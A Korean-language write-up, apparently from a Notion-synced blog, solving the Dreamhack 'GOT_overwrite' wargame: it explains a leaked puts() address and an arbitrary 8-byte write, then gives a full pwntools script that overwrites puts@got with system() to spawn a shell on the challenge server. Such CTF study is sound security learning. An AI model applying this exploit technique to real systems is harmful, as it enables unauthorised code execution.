---
title: "GOT_overwrite"
date: 2026-12-08
summary: "GOT_overwrite 문제 풀이"
tags: ["Wargame"]
updated: 2026-12-08
# 이 파일은 Notion 에서 만들어졌습니다. 직접 고치면 다음 동기화에 덮입니다.
# 원본: https://app.notion.com/p/GOT_overwrite-430830f66e3d8069ace1da400cae0d61
---
# Structure
![main()](4a87c09206.png)
main() 함수에서 0x40 크기의 command 배열을 선언하고, dlsym() 함수로 RTLD_DEFAULT로 프로세스 전체에서 puts() 함수의 실제 주소를 출력한다.
후에 세가지 입력을 받는데, 첫 번째 입력으로는 command 크기보다 1 작은 입력 값을 받아 command에 저장한다.
두 번째 입력은 8바이트 크기의 주소를 입력받아 where 변수 데이터를 저장할 주소를 수정할 수 있는 입력이다.
세 번째 입력은 수정한 주소에 원하는 값을 8바이트 입력할 수 있다.
마지막으로 입력한 값을 puts() 함수를 실행해 출력한다.
![checksec](b20dcf0efb.png)
RELRO, PIE를 제외한 보호 기법들이 걸려있다.
# Vuln
puts() 함수 주소가 출력되기에, puts() 함수 오프셋을 빼면 바로 libc base 주소를 얻을 수 있다.<br>구한 libc base 주소에 system() 함수 오프셋과 “/bin/sh” 문자열 오프셋을 더해 메모리에 적재된 함수 실행 주소를 얻을 수 있다.
2,3번째 입력으로 원하는 주소에 8바이트 값을 입력할 수 있기에, got를 조작하여 puts() 함수를 호출해도 내가 원하는 함수를 실행시킬 수 있다.
main() 함수 마지막에 `puts(command)`를 실행하는데, command에 `“/bin/sh”` 문자열과 puts@got의 값을 system() 함수로 조작한다면 `system(”/bin/sh”)`을 실행시킬 수 있다.
# Exploit
```python
from pwn import *

# p = process('./got_overwrite')
p = remote('host3.dreamhack.games', 19263)
e = ELF('./GOT_overwrite/got_overwrite')
libc = ELF('./GOT_overwrite/libc.so.6')

puts_off = libc.sym['puts']
system_off = libc.sym['system']

p.recvuntil(b'puts: ')
puts_addr = int(p.recvline().strip(), 16)
libc_base = puts_addr - puts_off
system_addr = p64(libc_base + system_off)

p.sendafter(b'command: ', b'/bin/sh')
p.sendafter(b'where: ', p64(e.got['puts']))
p.sendafter(b'value: ', system_addr)
p.interactive()
```
따라서 출력되는 puts() 함수의 주소에 오프셋을 빼고 libc base 주소를 구한 후, system() 함수와 “/bin/sh” 문자열의 주소를 구한 다음 where 변수의 주소를 puts@got로 변경 후 system() 함수 주소를 입력하는 코드를 실행하면
![](27963aee20.png)
플래그를 얻을 수 있다.
# Notes
read()로 정확한 바이트만 입력을 받을 시에는 sendline으로 보내면 개행이 밀려 다음 입력으로 들어가니 sendafter()나 send()와 같이 개행이 없는 함수로 보내자.
